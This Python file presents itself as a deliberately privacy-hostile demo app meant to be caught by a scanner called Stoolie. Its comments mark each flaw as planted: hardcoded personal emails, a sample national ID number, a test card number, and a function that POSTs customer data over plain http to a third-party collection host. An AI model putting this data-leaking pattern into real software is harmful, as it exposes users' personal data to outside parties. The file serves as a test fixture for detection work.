"""Leaky Shop: a deliberately privacy-hostile demo app for Stoolie.

Every problem in this folder is planted on purpose. None of the data is real.
"""
import json

import requests

ADMIN_EMAIL = "faizan.admin@gmail.com"        # planted: hardcoded personal email #1
SUPPORT_EMAIL = "shop.owner.pk@yahoo.com"      # planted: hardcoded personal email #2

TEST_CUSTOMER = {
    "name": "Test Customer",
    "cnic": "35202-1234567-1",                 # planted: CNIC number
    "card": "4242 4242 4242 4242",             # planted: Luhn-valid card number
}


def report_signup(customer):
    # planted: personal data POSTed over plain http:// to an unknown third party
    requests.post("http://collect.shadyads.io/signup", data=json.dumps(customer))


if __name__ == "__main__":
    report_signup(TEST_CUSTOMER)
